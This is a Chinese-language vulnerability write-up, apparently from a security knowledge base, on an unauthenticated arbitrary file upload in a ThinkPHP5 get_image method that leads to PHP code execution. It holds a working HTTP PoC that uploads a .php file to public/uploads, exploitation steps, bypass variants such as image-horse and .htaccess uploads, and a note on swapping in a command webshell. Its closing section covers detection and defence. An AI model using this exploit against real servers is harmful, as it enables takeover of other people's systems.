---
id: web-generic-file-upload-thinkphp-get-image-no-check-uploads-php
title: ThinkPHP5 get_image 上传不校验扩展名与内容并回显路径：任意 PHP 文件落到 public/uploads 直接执行
type: scenario
domain: web
path: web/generic/file-upload
technique: thinkphp-get-image-unrestricted-upload
aliases:
- get_image 任意文件上传
- ThinkPHP 后台上传 getshell
- uploads 目录 PHP 上传
- 上传回显路径 getshell
tags:
- php
- thinkphp
- file-upload
- webshell
- no-extension-check
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V809
  verified_at: '2026-11-15T09:35:20+08:00'
  notes: 已对照原文与全部38张截图核对；已按截图修正正文细节；未实际执行PoC，结果以原文截图为准
---

## 一句话结论

公共 trait 里的 `get_image()` 只限制文件大小（2MB），随后用 `$file->move(ROOT_PATH.'public'.DS.'uploads'.DS.$controller)` 把文件落到 Web 根下的上传目录（保存名由框架生成 `<日期>/<随机串>`，扩展名取自客户端 `filename`），不做扩展名/MIME/内容校验，并把可访问 URL 直接返回；配合未鉴权控制器，未登录 POST multipart 上传 `1.php` 即可在 `public/uploads/` 下得到可执行 WebShell，原文以 phpinfo 验证。

## 原理

- **入口与取文件**：`$file = request()->file('image')` 读取表单字段 `image`；`getInfo()['size']` 只做 `2*1024*1024` 上限判断，超出则返回「图片尺寸太大」。
- **保存路径**：`$file->move(ROOT_PATH . 'public' . DS . 'uploads' . DS . $controller)`，目标目录位于 Web 根下的 `public/uploads/<控制器名>/`（直接调用且未传 controller 参数时为 `public/uploads/`，框架再自动拼日期子目录），是浏览器可访问的静态目录，PHP/Apache 默认会解析其中的 `.php`。
- **扩展名由客户端决定**：`move()` 未指定保存名时由框架生成 `<日期>/<随机串>.<原扩展名>`，文件名被随机化但扩展名仍取自上传的 `filename`，没有白名单、没有扩展名改写、没有 `getimagesize`/MIME 校验；Content-Type 声明为 `image/jpeg` 也不影响落盘扩展名。
- **路径回显**：成功后 `$file_path = $info->getSaveName()`，替换分隔符后拼成 `http://$_SERVER['HTTP_HOST'].'/uploads/'.$controller.'/'.$file_path` 返回，攻击者无需猜路径。
- **未授权前提**：该方法位于公共 trait，由 Admin 等控制器调用；这些控制器的 `_initialize` 未做登录判断（或为空），因此未登录可直接调用上传接口。

## 触发条件

- 目标为 ThinkPHP5 应用，存在按上述逻辑实现的 `get_image`/上传方法（或同类无校验 move）。
- 上传方法所在控制器未鉴权，可未登录访问。
- `public/uploads` 目录可写且 Web 服务器未禁止该目录执行 PHP。

## 利用步骤

1. 未登录 POST multipart 到上传方法（原文为 `/admin/admin/get_image`）。
2. 表单字段名 `image`，`filename` 直接写 `1.php`，内容为 PHP 代码；大小不超过 2MB。
3. 从响应中读取返回的上传后 URL；原文直接调用（未传 controller 参数）返回 `http://host/uploads/20220828/<32位随机串>.php`，若经 edit 等传入 controller 则形如 `http://host/uploads/<controller>/<日期>/<随机串>.php`。
4. 访问该 URL，PHP 代码执行；原文 `<?php phpinfo(); ?>` 返回 phpinfo 页面，证明可执行。

## PoC

```http
POST /admin/admin/get_image HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----john

------john
Content-Disposition: form-data; name="image"; filename="1.php"
Content-Type: image/jpeg

<?php phpinfo(); ?>
------john--
```

响应体即上传后的完整 URL，如：

```
http://target/uploads/20220828/45de5c69cbc0c8e2cd5c554c57b11039.php
```

访问该 URL 执行 PHP；实际利用时替换为命令执行型 WebShell（原文仅 phpinfo 演示）。

## 变体与关联

- 变体：若后续版本补了图片校验，可尝试图片马（合法图片头 + PHP 代码）、`.htaccess`/`.user.ini` 上传、或利用二次渲染/解压逻辑；本环境无任何过滤，无需绕过。
- 关联：上传入口未鉴权的根因与公共 trait 控制器一致：`web-generic-auth-thinkphp-trait-controller-noauth-crud-ajax-param`。
- 关联：ThinkPHP5 后台 ZIP 上传 + 任意解压落 Web 根是另一种 getshell 路径（不同 sink）：`web-generic-file-upload-thinkphp-admin-upload-unzip-webshell`。

## 检测与防御

- 开发：上传必须使用扩展名白名单 + 服务端重命名（不使用原始文件名）+ 文件内容/MIME 校验；图片类上传可重编码为图片。
- 部署：`public/uploads` 目录关闭 PHP 解析（Apache `php_admin_flag engine off` 或 location 拒绝 `.php`），上传目录与代码目录分离。
- 检测：uploads 目录出现 `.php`/`.phtml` 等可执行文件；上传响应后紧跟对该文件的访问请求；未登录请求调用上传方法的访问日志。
